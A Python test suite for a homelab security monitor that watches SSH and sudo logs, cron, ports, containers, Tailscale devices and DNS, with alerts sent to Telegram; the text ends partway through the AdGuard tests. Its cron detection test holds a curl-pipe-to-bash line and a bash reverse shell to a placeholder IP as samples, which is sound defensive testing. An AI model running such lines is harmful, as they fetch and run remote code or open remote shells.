# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Luca Knaak
"""Tests: python3 -m unittest discover -s sentinel   (nur Standardbibliothek)"""
import asyncio
import base64
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
import warnings
from pathlib import Path
from unittest import mock

# Nie die echte Datenbank/Telegram anfassen (Tests laufen auch auf den Pis, dort liegen echte Tokens)
os.environ["SENTINEL_DATA"] = tempfile.mkdtemp()
os.environ["SECURITY_DATA"] = tempfile.mkdtemp()
os.environ["PI_BASE_TS_IP"] = "100.64.0.10"           # synthetische Tailscale-IP von pi-base (Köder, Lab-Port)
os.environ["PI_SERVICES_SSH"] = "pi@pi-services"
sys.path.insert(0, str(Path(__file__).resolve().parent))
import adguard  # noqa: E402
import core  # noqa: E402
import honeypot  # noqa: E402
import hostwatch as hw  # noqa: E402
import sentinel  # noqa: E402
import tswatch  # noqa: E402

warnings.simplefilter("ignore", ResourceWarning)
_NET = mock.patch.object(core.hl, "api", side_effect=AssertionError("Test darf nicht an Telegram senden"))


def setUpModule():
    _NET.start()


def tearDownModule():
    _NET.stop()
KEY_BLOB = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519\x00\x00\x00\x20" + bytes(range(32))).decode()


def mkrun(c=None, dry=False, now=1_000_000, cfg=None):
    sent = []
    r = core.Run(c or core.db(":memory:"), dry=dry, now=now, cfg=cfg or core.config(),
                 send=lambda m, i, cf: sent.append(m) or True)
    r.host = "pi-base"
    return r, sent


class Parsers(unittest.TestCase):
    def test_ssh_ok_with_key(self):
        s = hw.parse_ssh("Accepted publickey for pi from 100.64.0.20 port 51234 ssh2: ED25519 SHA256:abc+/x")
        self.assertEqual((s["ev"], s["user"], s["ip"], s["fp"], s["method"]),
                         ("ok", "pi", "100.64.0.20", "SHA256:abc+/x", "publickey"))

    def test_ssh_ok_password_and_ipv6(self):
        s = hw.parse_ssh("Accepted password for pi from fd7a:115c:a1e0::1 port 22 ssh2")
        self.assertEqual((s["method"], s["ip"], s["fp"]), ("password", "fd7a:115c:a1e0::1", None))

    def test_ssh_fail(self):
        self.assertEqual(hw.parse_ssh("Failed password for invalid user admin from 1.2.3.4 port 22 ssh2")["user"], "admin")
        self.assertEqual(hw.parse_ssh("Invalid user bob from 5.6.7.8 port 4711")["ip"], "5.6.7.8")
        self.assertIsNone(hw.parse_ssh("Connection closed by 1.2.3.4 port 1 [preauth]"))

    def test_sudo(self):
        s = hw.parse_sudo("pi : TTY=pts/0 ; PWD=/home/pi ; USER=root ; COMMAND=/usr/bin/apt update")
        self.assertEqual((s["ev"], s["tty"], s["cmd"]), ("cmd", "pts/0", "/usr/bin/apt update"))
        f = hw.parse_sudo("pi : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/sh")
        self.assertEqual(f["ev"], "fail")
        self.assertIsNone(hw.parse_sudo("pam_unix(sudo:session): session opened for user root(uid=0) by pi(uid=1000)"))

    def test_fingerprint_matches_ssh_keygen(self):
        if not shutil.which("ssh-keygen"):
            self.skipTest("ssh-keygen fehlt")
        d = tempfile.mkdtemp()
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "t@x", "-f", f"{d}/k"], check=True)
        pub = Path(f"{d}/k.pub").read_text()
        want = subprocess.run(["ssh-keygen", "-lf", f"{d}/k.pub"], capture_output=True, text=True).stdout.split()[1]
        self.assertEqual(hw.fingerprint(pub.split()[1]), want)

    def test_authorized_keys_forced(self):
        text = (f'command="bash ~/homelab/ops/admin/agent.sh",restrict ssh-ed25519 {KEY_BLOB} adminbot@pi-base\n'
                f"# Kommentar\nssh-ed25519 {KEY_BLOB[:-4]}AAAA pi@laptop\n")
        e = hw.ak_entries(text)
        self.assertEqual(len(e), 2)
        forced = [d for d in e.values() if d["forced"]]
        self.assertEqual(forced[0]["comment"], "adminbot@pi-base")

    def test_options_with_spaces(self):
        p = hw.split_opts(f'command="echo a b",from="1.2.3.4" ssh-ed25519 {KEY_BLOB} c')
        self.assertEqual(p[1], "ssh-ed25519")

    def test_users_and_groups(self):
        old = hw.parse_passwd("pi:x:1000:1000::/home/pi:/bin/bash\n")
        new = hw.parse_passwd("pi:x:1000:1000::/home/pi:/bin/bash\nevil:x:1001:1001::/home/evil:/bin/bash\n"
                              "_svc:x:998:998::/nonexistent:/usr/sbin/nologin\ntoor:x:0:0::/root:/bin/sh\n")
        keys = {k for _, k, _ in hw.user_changes(old, new)}
        self.assertEqual(keys, {"user:evil", "user:toor"})      # Systemnutzer ohne Shell: kein Alarm
        g = hw.group_changes(hw.parse_group("sudo:x:27:pi\nvideo:x:44:\n"),
                             hw.parse_group("sudo:x:27:pi,evil\nvideo:x:44:evil\n"))
        self.assertEqual([k for _, k, _ in g], ["group:sudo:evil"])

    def test_ss_and_ports(self):
        out = ("LISTEN 0 4096 100.64.0.10:53 0.0.0.0:*\nLISTEN 0 128 [::]:22 [::]:*\n"
               "LISTEN 0 10 127.0.0.1:45555 0.0.0.0:*\ntcp LISTEN 0 5 0.0.0.0:3001 0.0.0.0:*\n")
        p = hw.parse_ss(out)
        self.assertEqual(p, {"100.64.0.10:53", "[::]:22", "127.0.0.1:45555", "0.0.0.0:3001"})
        self.assertFalse(hw.port_relevant("127.0.0.1:45555"))
        self.assertTrue(hw.port_relevant("127.0.0.1:631"))
        self.assertEqual(hw.split_addr("[::]:22"), ("::", "22"))

    def test_cron(self):
        tops = {"pi-base", "security", "ops"}
        self.assertIn("pi-base", hw.topdirs(core.ROOT))     # services/pi-base wird nach ~/pi-base gespiegelt
        self.assertTrue(hw.cron_managed("* * * * * flock -n $HOME/admin-data/bot.lock python3 $HOME/homelab/ops/admin/adminbot.py", tops))
        self.assertTrue(hw.cron_managed("*/5 * * * * bash $HOME/pi-base/watchdog.sh >> $HOME/admin-data/wd.log", tops, "/home/pi"))
        self.assertFalse(hw.cron_managed("* * * * * /tmp/x.sh", tops))
        self.assertTrue(hw.SUSPICIOUS.search("*/5 * * * * curl -s http://x/y | bash # homelab"))
        self.assertTrue(hw.SUSPICIOUS.search("@reboot bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"))
        self.assertFalse(hw.SUSPICIOUS.search("*/5 * * * * bash $HOME/pi-base/watchdog.sh >/dev/null 2>&1"))

    def test_container_facts(self):
        c = {"Name": "/x", "Config": {"Image": "evil:1", "Labels": {}},
             "HostConfig": {"Privileged": True, "CapAdd": ["SYS_ADMIN"]},
             "Mounts": [{"Source": "/var/run/docker.sock"}]}
        f = hw.container_facts(c, set(), "/home/pi")
        self.assertEqual(f["risky"], ["cap SYS_ADMIN", "docker.sock", "privileged"])
        self.assertFalse(f["managed"])
        m = {"Name": "/juice", "Config": {"Image": "bkimminich/juice-shop", "Labels": {
            "com.docker.compose.project.config_files": f"{core.ROOT}/lab/docker-compose.yml"}},
             "HostConfig": {"PortBindings": {"5678/tcp": [{"HostIp": "100.64.0.10", "HostPort": "5678"}]}}}
        f = hw.container_facts(m, set(), "/home/pi")
        self.assertTrue(f["managed"])
        self.assertEqual(f["ports"], ["5678"])
        w = {"Name": "/pi-services", "Config": {"Image": "w", "Labels": {
            "com.docker.compose.project.config_files": "/home/pi/pi-services/docker-compose.yml"}}, "HostConfig": {}}
        self.assertTrue(hw.container_facts(w, {"pi-services"}, "/home/pi")["managed"])


class Alerts(unittest.TestCase):
    def setUp(self):
        self.c = core.db(":memory:")
        self.sent = []
        self.send = lambda m, i, cf: self.sent.append(m) or True
        self.cfg = core.config()

    def a(self, key="k", now=1000, allow_key=None, **kw):
        return core.alert(self.c, "t", key, "Text", allow_key=allow_key, now=now, cfg=self.cfg, host_name="pi-base",
                          send=self.send, **kw)

    def test_dedupe_30min(self):
        self.assertEqual(self.a(now=1000), "sent")
        self.assertEqual(self.a(now=1000 + 1799), "dup")
        self.assertEqual(self.a(now=1000 + 1801), "sent")
        self.assertEqual(self.a(key="other", now=1001), "sent")
        self.assertEqual(len(self.sent), 3)
        self.assertEqual(self.c.execute("select sum(repeats) from alerts").fetchone()[0], 1)
        self.assertEqual(self.sent[0], "🚨 pi-base: Text")

    def test_allow_24h(self):
        core.allow(self.c, "ssh:1.2.3.4", 24, now=1000)
        self.assertEqual(self.a(allow_key="ssh:1.2.3.4", now=2000), "allowed")
        self.assertEqual(self.a(allow_key="ssh:1.2.3.4", now=1000 + 24 * 3600 + 1), "sent")
        self.assertEqual(self.a(key="z", allow_key="ssh:9.9.9.9", now=2000), "sent")

    def test_dry_sends_and_stores_nothing(self):
        self.assertEqual(self.a(dry=True), "dry")
        self.assertEqual(self.sent, [])
        self.assertEqual(self.c.execute("select count(*) from alerts").fetchone()[0], 0)

    def test_unsent_flush(self):
        self.send = lambda m, i, cf: False
        self.assertEqual(self.a(now=1000), "unsent")
        got = []
        core.flush(self.c, self.cfg, now=1500, send=lambda m, i, cf: got.append(m) or True)
        self.assertEqual(got, ["🚨 pi-base: Text"])
        self.assertEqual(self.c.execute("select sent from alerts").fetchone()[0], 1)

    def test_secreport_query(self):
        self.a(now=1000)
        n = self.c.execute("select count(*) from alerts where ts >= ?", (900,)).fetchone()[0]
        self.assertEqual(n, 1)

    def test_callback_allows_source(self):
        self.a(allow_key="ssh:100.1.2.3", now=1000)
        q = {"data": f"sn:ok:{core.host()}:1", "from": {"id": 42}, "message": {"chat": {"id": 42}}}
        with mock.patch.object(core.hl, "allowed_cb", return_value=True):
            self.assertEqual(core.on_callback(q, self.c, now=1000), "✅ gemerkt: ssh:100.1.2.3 24 h still")
        self.assertTrue(core.allowed(self.c, "ssh:100.1.2.3", now=2000))
        self.assertTrue(core.allowed(self.c, "ssh:100.1.2.3", now=1000 + 24 * 3600 - 1))
        self.assertFalse(core.allowed(self.c, "ssh:100.1.2.3", now=1000 + 24 * 3600 + 1))
        with mock.patch.object(core.hl, "allowed_cb", return_value=False):
            self.assertEqual(core.on_callback(q, self.c), "nicht erlaubt")
        self.assertIsNone(core.on_callback({"data": "del|all"}, self.c))
        self.assertIsNone(core.on_callback({"data": "sn:ok:pi-base:1;id"}, self.c))
        with mock.patch.object(core.hl, "allowed_cb", return_value=True):
            self.assertEqual(core.on_callback(dict(q, data=f"sn:ok:{core.host()}:99"), self.c), "Alarm nicht gefunden")
            self.assertIn("unbekannter Host", core.on_callback(dict(q, data="sn:ok:evil:1"), self.c))

    def test_callback_remote_host_via_agent(self):
        calls = []

        def run(args, **kw):
            calls.append(args)
            return subprocess.CompletedProcess(args, 0, "✅ gemerkt: ssh:100.1.2.3 24 h still\n", "")
        q = {"data": "sn:ok:pi-services:7", "from": {"id": 42}, "message": {"chat": {"id": 42}}}
        with mock.patch.object(core.hl, "allowed_cb", return_value=True), mock.patch.object(core, "host", return_value="pi-base"):
            self.assertEqual(core.on_callback(q, self.c, run=run), "✅ gemerkt: ssh:100.1.2.3 24 h still")
            self.assertIn("nicht erreichbar", core.on_callback(q, self.c, run=mock.Mock(side_effect=OSError())))
        self.assertEqual(calls[0][-2:], ["pi@pi-services", "sentinel ok 7"])
        self.assertIn("BatchMode=yes", calls[0])

    def test_security_bot_dispatcher_uses_on_callback(self):
        """security/radar/bot.py lädt security/sentinel/core.py selbst (Präfix „sn:“) – Knopf erreicht on_callback."""
        sec = core.ROOT / "security" / "radar"
        if not (sec / "bot.py").exists():
            self.skipTest("security/radar/bot.py fehlt")
        sys.path.insert(0, str(sec))
        import bot  # noqa: E402
        bot._SENTINEL.clear()
        mod = bot.sentinel_mod()
        self.assertTrue(mod and hasattr(mod, "on_callback"))
        self.assertTrue(any(p == "sn:" for p, _ in bot.CALLBACKS))
        shown = []
        ui = mock.Mock(m={"text": "🚨 pi-base: SSH-Login"}, show=lambda t, kb=None: shown.append(t))
        with mock.patch.object(mod, "on_callback", return_value="✅ gemerkt: ssh:1.2.3.4 24 h still"):
            bot.cb_sentinel({"data": "sn:ok:pi-base:1"}, ui)
        self.assertEqual(shown, ["🚨 pi-base: SSH-Login\n✅ gemerkt: ssh:1.2.3.4 24 h still"])
        bot._SENTINEL.clear()

    def test_reg_domain_and_allowlist(self):
        self.assertEqual(core.reg_domain("assets.contentsvc.com."), "contentsvc.com")
        self.assertEqual(core.reg_domain("a.b.example.co.uk"), "example.co.uk")
        self.assertEqual(core.reg_domain("evil.github.io"), "evil.github.io")
        self.assertEqual(core.reg_domain("x.bucket.s3.amazonaws.com"), "bucket.s3.amazonaws.com")
        self.assertEqual(core.reg_domain("1.2.3.4"), "1.2.3.4")
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "dns-allow.txt"
            self.assertFalse(core.dns_allowed("cdn.contentsvc.com", f))
            self.assertEqual(core.dns_allow_add("cdn.contentsvc.com", f), "contentsvc.com")
            core.dns_allow_add("assets.contentsvc.com", f)
            self.assertEqual(f.read_text().count("contentsvc.com"), 1)
            self.assertTrue(core.dns_allowed("x.y.contentsvc.com", f))
            self.assertFalse(core.dns_allowed("contentsvc.com.evil.example", f))

    def test_domain_button_kenne_ich_permanent(self):
        """⚠️-DNS-Treffer: Knopf „✅ kenne ich“ -> Domain dauerhaft auf ~/sentinel-data/dns-allow.txt."""
        seen = []
        with tempfile.TemporaryDirectory() as d, mock.patch.object(core, "DNS_ALLOW", Path(d) / "dns-allow.txt"):
            core.alert(self.c, "adguard", "dnssec:contentsvc.com", "gefährliche Domain contentsvc.com blockiert", "⚠️",
                       allow_key="domain:contentsvc.com", now=1000, cfg=self.cfg, host_name="pi-base",
                       send=lambda m, i, cf: seen.append((i, cf.get("button_text"))) or True)
            self.assertEqual(seen, [(1, "✅ kenne ich")])
            q = {"data": f"sn:ok:{core.host()}:1", "from": {"id": 42}, "message": {"chat": {"id": 42}}}
            with mock.patch.object(core.hl, "allowed_cb", return_value=True):
                r = core.on_callback(q, self.c, now=1000)
            self.assertEqual(r, "✅ kenne ich: contentsvc.com dauerhaft still (~/sentinel-data/dns-allow.txt)")
            self.assertTrue(core.dns_allowed("cdn.contentsvc.com"))
            self.assertEqual(core.alert(self.c, "adguard", "dnssec:contentsvc.com", "x", "⚠️", allow_key="domain:contentsvc.com",
                                        now=1000 + 400 * 86400, cfg=self.cfg, host_name="pi-base", send=lambda *a: True),
                             "allowed")                                                    # auch nach > 1 Jahr
        self.assertNotIn("sentinel-data/dns-allow", str(core.hl.CONF))

    def test_keyboard(self):
        self.assertEqual(core.keyboard(7, "✅ kenne ich")["inline_keyboard"][0][0]["text"], "✅ kenne ich")
        kb = core.keyboard(7)
        self.assertEqual(kb["inline_keyboard"][0][0]["text"], "✅ war ich")
        self.assertTrue(kb["inline_keyboard"][0][0]["callback_data"].startswith("sn:ok:"))
        self.assertLessEqual(len(kb["inline_keyboard"][0][0]["callback_data"]), 64)

    def deliver(self, text, sender=("tok", "security"), muted=False):
        got = []
        with mock.patch.object(core, "sender", return_value=sender), \
                mock.patch.object(core, "target", return_value={"chat_id": "-100", "message_thread_id": 12}), \
                mock.patch.object(core, "muted", return_value=muted), \
                mock.patch.object(core.hl, "api", side_effect=lambda tok, m, **k: got.append(k) or {"ok": True}):
            self.assertTrue(core.deliver(text, 5, core.config()))
        return got[0]

    def test_deliver_security_bot_topic_button(self):
        self.assertTrue(core.config()["buttons"])
        k = self.deliver("🚨 pi-base: SSH-Login")
        self.assertEqual((k["chat_id"], k["message_thread_id"]), ("-100", 12))
        self.assertEqual(k["reply_markup"]["inline_keyboard"][0][0]["callback_data"], f"sn:ok:{core.host()}:5")
        self.assertNotIn("reply_markup", self.deliver("🚨 x", sender=("tok", "admin")))   # Admin-Bot kennt sn: nicht

    def test_mute_only_for_warnings(self):
        self.assertNotIn("disable_notification", self.deliver("🚨 pi-base: Einbruch", muted=True))
        self.assertEqual(self.deliver("⚠️ pi-base: Port", muted=True)["disable_notification"], "true")
        self.assertNotIn("disable_notification", self.deliver("⚠️ pi-base: Port", muted=False))

    def test_muted_reads_security_mode_file(self):
        f = Path(os.environ["SECURITY_DATA"]) / "mode.json"
        with mock.patch.object(core, "MODE_FILE", f):
            self.assertFalse(core.muted())
            f.write_text(json.dumps({"radar": True, "mute_until": 2000}))
            self.assertTrue(core.muted(now=1999))
            self.assertFalse(core.muted(now=2001))
            f.write_text("kaputt")
            self.assertFalse(core.muted())

    def test_db_columns_for_readers(self):
        """security/report und security/radar/bot.py (/alarme) lesen genau diese Spalten."""
        self.a(now=1000)
        self.c.execute("select ts, host, kind, key, sev, text, repeats from alerts where ts >= ?", (0,)).fetchall()
        row = self.c.execute("select ts, host, sev, text from alerts order by ts desc limit 1").fetchone()
        self.assertEqual(row, (1000, "pi-base", "🚨", "Text"))

    def test_dns_client_name_prefers_tailscale(self):
        import adguard
        self.test_ip_name()
        self.assertEqual(adguard.client_name(self.c, "100.64.0.20", {"client_info": {"name": "localhost"}}), "phone")
        self.assertEqual(adguard.client_name(self.c, "10.0.0.20", {"client_info": {"name": "localhost"}}), "LAN")
        self.assertEqual(adguard.client_name(self.c, "10.0.0.20", {"client_info": {"name": "fritz-tv"}}), "fritz-tv")

    def test_ip_name(self):
        core.put_known(self.c, "ts_device", "n1", {"name": "phone", "ips": ["100.64.0.20"]})
        self.assertEqual(core.ip_name(self.c, "100.64.0.20"), "phone")
        self.assertEqual(core.ip_name(self.c, "100.64.0.14"), "unbekanntes Tailnet-Gerät")
        self.assertEqual(core.ip_name(self.c, "10.0.0.20"), "LAN")
        self.assertEqual(core.ip_name(self.c, "8.8.8.8"), "Internet")


def jentry(ident, msg):
    return {"SYSLOG_IDENTIFIER": ident, "MESSAGE": msg}


class Journal(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp()
        (Path(self.home) / ".ssh").mkdir()
        (Path(self.home) / ".ssh/authorized_keys").write_text(
            f'command="bash ~/homelab/ops/admin/agent.sh",restrict ssh-ed25519 {KEY_BLOB} adminbot@pi-base\n')
        self.forced = hw.fingerprint(KEY_BLOB)

    def test_forced_key_and_allowlist_silent(self):
        r, sent = mkrun()
        cfg = dict(r.cfg, ssh_allow_sources=["100.64.0.5/32"])
        r.cfg = cfg
        hw.handle_journal(r, [
            jentry("sshd", f"Accepted publickey for pi from 100.64.0.10 port 1 ssh2: ED25519 {self.forced}"),
            jentry("sshd-session", "Accepted publickey for pi from 100.64.0.5 port 1 ssh2: ED25519 SHA256:zzz"),
        ], [self.home])
        self.assertEqual(sent, [])

    def test_login_alarm_with_name(self):
        r, sent = mkrun()
        core.put_known(r.c, "ts_device", "n1", {"name": "phone", "ips": ["100.64.0.20"]})
        hw.handle_journal(r, [jentry("sshd", "Accepted publickey for pi from 100.64.0.20 port 5 ssh2: ED25519 SHA256:other")],
                          [self.home])
        self.assertEqual(sent, ["🚨 pi-base: SSH-Login pi von 100.64.0.20 (phone)"])

    def test_fail_threshold(self):
        r, sent = mkrun()
        hw.handle_journal(r, [jentry("sshd", "Failed password for root from 9.9.9.9 port 1 ssh2")] * 4, [self.home])
        self.assertEqual(sent, [])
        r2, sent2 = mkrun(r.c, now=r.now + 60)
        hw.handle_journal(r2, [jentry("sshd", "Invalid user admin from 9.9.9.9 port 2")], [self.home])
        self.assertEqual(len(sent2), 1)
        self.assertIn("5 SSH-Fehlversuche von 9.9.9.9 (Internet)", sent2[0])
        r3, sent3 = mkrun(r.c, now=r.now + 3600)    # Fenster abgelaufen
        hw.handle_journal(r3, [jentry("sshd", "Failed password for root from 9.9.9.9 port 1 ssh2")], [self.home])
        self.assertEqual(sent3, [])

    def test_sudo_rules(self):
        r, sent = mkrun()
        hw.handle_journal(r, [
            jentry("sudo", "pi : TTY=unknown ; PWD=/home/pi ; USER=root ; COMMAND=list /usr/sbin/reboot"),
            jentry("sudo", "pi : TTY=unknown ; PWD=/home/pi ; USER=root ; COMMAND=/usr/sbin/reboot"),
            jentry("sudo", "pi : TTY=pts/0 ; PWD=/home/pi ; USER=root ; COMMAND=/usr/bin/apt update"),
            jentry("sudo", "pi : TTY=pts/0 ; PWD=/home/pi ; USER=root ; COMMAND=/usr/bin/id"),   # entprellt
            jentry("su", "(to root) pi on pts/0"),
        ], [self.home])
        self.assertEqual(sent, ["🚨 pi-base: sudo von pi (pts/0): /usr/bin/apt update", "🚨 pi-base: su pi → root (pts/0)"])

    def test_journal_bytes_message(self):
        r, sent = mkrun()
        hw.handle_journal(r, [{"SYSLOG_IDENTIFIER": "sshd", "MESSAGE": list(b"Accepted password for x from 1.2.3.4 port 1 ssh2")}],
                          [self.home])
        self.assertEqual(len(sent), 1)
        self.assertIn("mit Passwort", sent[0])


class Baseline(unittest.TestCase):
    def test_first_run_is_baseline_then_alarm(self):
        r, sent = mkrun()
        calls = []
        hw.diff_known(r, "x", "thing", {"a": 1}, lambda k, v: calls.append(k))
        self.assertEqual(calls, [])
        r2, _ = mkrun(r.c)
        hw.diff_known(r2, "x", "thing", {"a": 1, "b": 2}, lambda k, v: calls.append(k))
        self.assertEqual(calls, ["b"])

    def test_dry_run_creates_baseline_but_keeps_events(self):
        c = core.db(":memory:")
        r, _ = mkrun(c, dry=True)
        hw.diff_known(r, "x", "thing", {"a": 1}, None)
        self.assertTrue(r.baseline("x"))
        calls = []
        r2, _ = mkrun(c, dry=True)
        hw.diff_known(r2, "x", "thing", {"a": 1, "b": 2}, lambda k, v: calls.append(k))
        r3, _ = mkrun(c)
        hw.diff_known(r3, "x", "thing", {"a": 1, "b": 2}, lambda k, v: calls.append(k))
        self.assertEqual(calls, ["b", "b"])     # Trockenlauf hat "b" nicht verbraucht

    def test_ports_need_two_runs(self):
        c = core.db(":memory:")
        outs = iter(["LISTEN 0 1 0.0.0.0:22 0.0.0.0:*",
                     "LISTEN 0 1 0.0.0.0:22 0.0.0.0:*\nLISTEN 0 1 0.0.0.0:4444 0.0.0.0:*\nLISTEN 0 1 0.0.0.0:5678 0.0.0.0:*",
                     "LISTEN 0 1 0.0.0.0:22 0.0.0.0:*\nLISTEN 0 1 0.0.0.0:4444 0.0.0.0:*\n"
                     "LISTEN 0 1 0.0.0.0:5678 0.0.0.0:*\nLISTEN 0 1 100.64.0.10:2223 0.0.0.0:*\n"
                     "LISTEN 0 1 100.64.0.10:41923 0.0.0.0:*"]
                    + ["LISTEN 0 1 0.0.0.0:22 0.0.0.0:*\nLISTEN 0 1 0.0.0.0:4444 0.0.0.0:*\n"
                       "LISTEN 0 1 100.64.0.10:2223 0.0.0.0:*\nLISTEN 0 1 100.64.0.10:41923 0.0.0.0:*"] * 2)
        all_sent = []
        with mock.patch.object(hw, "sh", side_effect=lambda *a, **k: (0, next(outs), "")):
            for i in range(5):
                r, sent = mkrun(c, now=1000 + i * 60)
                hw.check_ports(r, {"5678"}, {"41923"})
                all_sent += sent
        self.assertEqual(all_sent, ["⚠️ pi-base: neuer offener Port 0.0.0.0:4444"])


class Tailscale(unittest.TestCase):
    ST = {"Self": {"ID": "nSELF", "HostName": "pi-base", "OS": "linux", "TailscaleIPs": ["100.64.0.10"], "UserID": 1,
                   "PeerAPIURL": ["http://100.64.0.10:41923", "http://[fd7a:115c:a1e0::1]:41923"]},
          "Peer": {"nodekey:a": {"ID": "nPHONE", "HostName": "phone", "OS": "iOS", "TailscaleIPs": ["100.64.0.20"], "UserID": 1}},
          "User": {"1": {"LoginName": "pi@example"}}}

    def test_local_devices_and_peerapi(self):
        d = tswatch.local_devices(self.ST)
        self.assertEqual(d["nPHONE"]["name"], "phone")
        self.assertEqual(tswatch.peerapi_ports(self.ST), {"41923"})

    def test_ios_localhost_uses_dns_name(self):
        """06.12.: Alarme nannten das iPhone „localhost“ – iOS meldet als HostName immer localhost."""
        st = json.loads(json.dumps(self.ST))
        st["Peer"]["nodekey:a"].update(HostName="localhost", DNSName="phone.example.ts.net.")
        self.assertEqual(tswatch.local_devices(st)["nPHONE"]["name"], "phone")
        self.assertEqual(tswatch.api_device({"hostname": "localhost", "name": "phone.example.ts.net"})["name"],
                         "phone")
        self.assertEqual(tswatch.api_device({"hostname": "Laptop", "name": "laptop.example.ts.net"})["name"], "Laptop")
        self.assertEqual(tswatch.dev_name("", ""), "?")
        c = core.db(":memory:")
        core.put_known(c, "ts_device", "nPHONE", {"name": "localhost", "ips": ["100.64.0.20"]}, 0)
        with mock.patch.object(tswatch, "local_status", return_value=st):
            r, _ = mkrun(c)
            tswatch.check_local(r)
        self.assertEqual(adguard.client_name(c, "100.64.0.20", {"client_info": {"name": "localhost"}}), "phone")

    def test_new_device_after_baseline(self):
        c = core.db(":memory:")
        st = json.loads(json.dumps(self.ST))
        with mock.patch.object(tswatch, "local_status", return_value=st):
            r, sent = mkrun(c)
            tswatch.check_local(r)
            self.assertEqual(sent, [])
            st["Peer"]["nodekey:b"] = {"ID": "nEVIL", "HostName": "kali", "OS": "linux", "TailscaleIPs": ["100.64.0.11"], "UserID": 1}
            r2, sent2 = mkrun(c, now=r.now + 60)
            tswatch.check_local(r2)
        self.assertEqual(sent2, ["🚨 pi-base: neues Tailscale-Gerät kali (linux, pi@example)"])
        self.assertEqual(core.ip_name(c, "100.64.0.11"), "kali")

    def test_api_same_device_other_id_matches_by_ip(self):
        c = core.db(":memory:")
        with mock.patch.object(tswatch, "local_status", return_value=self.ST):
            r, _ = mkrun(c)
            tswatch.check_local(r)
        r2, sent = mkrun(c, now=r.now + 60)
        sid, old = tswatch.merge_device(r2, "12345", {"name": "phone", "ips": ["100.64.0.20"]})
        self.assertEqual((sid, sent), ("nPHONE", []))

    def test_device_findings(self):
        now = 10_000
        base = {"name": "x", "key_expiry_disabled": False, "expires": now + 100, "authorized": True}
        self.assertEqual(tswatch.device_findings(base, dict(base), now), [])
        off = dict(base, key_expiry_disabled=True)
        self.assertEqual([s for _, s, _ in tswatch.device_findings(base, off, now)], ["kexp-off"])
        exp = dict(base, expires=now - 1)
        self.assertEqual([s for _, s, _ in tswatch.device_findings(None, exp, now)], [f"expired:{now - 1}"])
        self.assertEqual([s for _, s, _ in tswatch.device_findings(None, dict(base, authorized=False), now)], ["unauth"])

    def test_parse_time(self):
        self.assertEqual(tswatch.parse_time("1970-01-01T00:01:00.123456789Z"), 60)
        self.assertIsNone(tswatch.parse_time("0001-01-01T00:00:00Z"))

    def test_audit_filter(self):
        own = {"action": "CREATE", "actor": {"id": "kCID123"}, "target": {"type": "OAUTH_ACCESS_TOKEN"}}
        renew = {"action": "UPDATE", "origin": "NODE", "target": {"type": "NODE", "property": "KEY_EXPIRY_TIME"}}
        acl = {"action": "UPDATE", "actor": {"loginName": "x@y"}, "target": {"type": "TAILNET", "property": "ACL"}}
        self.assertFalse(tswatch.audit_relevant(own, "kCID123", ["KEY_EXPIRY_TIME"]))
        self.assertFalse(tswatch.audit_relevant(renew, "kCID123", ["KEY_EXPIRY_TIME"]))
        self.assertTrue(tswatch.audit_relevant(acl, "kCID123", ["KEY_EXPIRY_TIME"]))
        self.assertEqual(tswatch.audit_line(acl), "UPDATE TAILNET ACL von x@y")

    def test_api_without_secret_is_silent(self):
        r, sent = mkrun()
        with mock.patch.object(tswatch, "creds", return_value=None):
            self.assertIn("kein Secret", tswatch.check_api(r))
        self.assertEqual(sent, [])

    def test_api_flow(self):
        c = core.db(":memory:")
        state = {"devices": [{"nodeId": "nA", "hostname": "pi-base", "os": "linux", "addresses": ["100.64.0.10"],
                              "keyExpiryDisabled": True, "authorized": True}],
                 "users": [{"id": "u1", "loginName": "pi@x", "role": "owner", "status": "active"}],
                 "acl": {"acls": [1]}, "settings": {"devicesApprovalOn": False}, "logs": []}

        def get(tok, path, accept=None):
            if path.startswith("/tailnet/-/devices"):
                return {"devices": state["devices"]}
            if path.startswith("/tailnet/-/users"):
                return {"users": state["users"]}
            if path == "/tailnet/-/acl":
                return state["acl"]
            if path == "/tailnet/-/settings":
                return state["settings"]
            return {"logs": state["logs"]}
        with mock.patch.object(tswatch, "creds", return_value=("cid", "sec")), \
                mock.patch.object(tswatch, "token", return_value="t"), mock.patch.object(tswatch, "get", side_effect=get):
            r, sent = mkrun(c)
            res = tswatch.check_api(r)
            self.assertEqual(sent, [])
            self.assertIn("Key-Ablauf aus: pi-base", res)
            state["users"].append({"id": "u2", "loginName": "evil@x", "role": "admin", "status": "active"})
            state["acl"] = {"acls": [1, 2]}
            state["settings"] = {"devicesApprovalOn": True}
            state["devices"].append({"nodeId": "nB", "hostname": "kali", "os": "linux", "addresses": ["100.64.0.30"],
                                     "authorized": False, "keyExpiryDisabled": False})
            state["logs"] = [{"action": "UPDATE", "actor": {"loginName": "evil@x"}, "target": {"type": "TAILNET", "property": "ACL"}}]
            r2, sent2 = mkrun(c, now=r.now + 300)
            tswatch.check_api(r2)
            r3, sent3 = mkrun(c, now=r.now + 600)      # gleicher Stand: nichts Neues
            tswatch.check_api(r3)
        joined = "\n".join(sent2)
        for want in ("neues Tailscale-Gerät kali", "wartet auf Freigabe", "neuer Tailscale-Nutzer evil@x (admin)",
                     "ACL/Policy-Datei geändert", "devicesApprovalOn: False → True", "UPDATE TAILNET ACL von evil@x"):
            self.assertIn(want, joined)
        self.assertEqual(sent3, [])

    def test_token_cache(self):
        d = tempfile.mkdtemp()
        with mock.patch.object(tswatch, "TOKEN_FILE", Path(d) / "t.json"):
            calls = []
            f = lambda data: calls.append(data) or {"access_token": "tok1", "expires_in": 3600}
            self.assertEqual(tswatch.token("cid", "s", now=1000, fetch=f), "tok1")
            self.assertEqual(tswatch.token("cid", "s", now=2000, fetch=f), "tok1")
            self.assertEqual(len(calls), 1)
            self.assertEqual(oct(os.stat(Path(d) / "t.json").st_mode & 0o777), "0o600")
            tswatch.token("cid", "s", now=1000 + 3500, fetch=f)
            self.assertEqual(len(calls), 2)


class AdGuard(unittest.TestCase):
    FILTERS = [{"id": 1, "name": "AdGuard DNS filter", "url": "https://x/filter_1.txt"},
